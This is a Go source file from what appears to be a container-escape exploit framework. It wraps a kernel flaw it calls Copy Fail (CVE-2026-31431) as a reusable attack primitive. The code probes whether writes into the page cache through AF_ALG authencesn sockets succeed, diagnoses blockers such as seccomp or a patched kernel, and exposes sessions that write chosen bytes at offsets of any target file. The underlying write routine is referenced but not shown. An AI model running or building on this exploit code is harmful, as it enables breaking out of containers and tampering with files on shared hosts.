package copyfail

import (
	"context"
	"strings"
	"time"

	"page-cache-container-escape/internal/core"
	"page-cache-container-escape/internal/probeutil"
)

// Primitive adapts Copy Fail (CVE-2026-31431) to the core.Primitive SPI.
type Primitive struct{}

func New() *Primitive { return &Primitive{} }

func (p *Primitive) Name() string { return "copyfail" }

func (p *Primitive) Capabilities() core.Capabilities {
	return core.Capabilities{
		Deterministic: true,
		Routes:        []string{"AF_ALG"},
		Requires:      []string{"AF_ALG authencesn"},
		MinChunkSize:  ChunkSize,
		MaxChunkSize:  ChunkSize,
	}
}

func (p *Primitive) Probe(ctx context.Context) (*core.ProbeResult, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	res := &core.ProbeResult{Name: p.Name()}
	start := time.Now()
	_, err := probeutil.WriteProbe(func(path string, offset int64, content []byte) error {
		return Write(path, offset, content, Write4)
	})
	res.Duration = time.Since(start)
	if err != nil {
		res.Status = "unavailable"
		res.Cause, res.Hint = classifyProbeError(err)
		res.RawError = err.Error()
		return res, nil
	}
	res.Status = "available"
	res.Route = "af-alg"
	res.Evidence = "temporary file page-cache write verified"
	return res, nil
}

func classifyProbeError(err error) (cause, hint string) {
	msg := strings.ToLower(err.Error())
	switch {
	case strings.Contains(msg, "bind af_alg") &&
		(strings.Contains(msg, "no such file") || strings.Contains(msg, "operation not permitted") || strings.Contains(msg, "not found")):
		return "AF_ALG authencesn not available", "kernel module algif_aead/authencesn may not be loaded or accessible in this container"
	case strings.Contains(msg, "create af_alg") || strings.Contains(msg, "accept af_alg"):
		return "AF_ALG socket setup failed", "AF_ALG may be blocked by seccomp or missing from the kernel"
	case strings.Contains(msg, "not visible"):
		return "probe write did not land in page cache", "kernel may be patched or Copy Fail is unavailable"
	case strings.Contains(msg, "permission denied"):
		return "page-cache access denied", "check container security policy or target permissions"
	default:
		return "Copy Fail probe failed", "see diagnostics for the underlying error"
	}
}

func (p *Primitive) OpenWrite(ctx context.Context, target core.WriteTarget) (core.WriteSession, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return &session{path: target.Path}, nil
}

type session struct {
	path string
}

func (s *session) WriteAt(ctx context.Context, offset int64, data []byte) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return Write(s.path, offset, data, Write4)
}

func (s *session) Close() error { return nil }
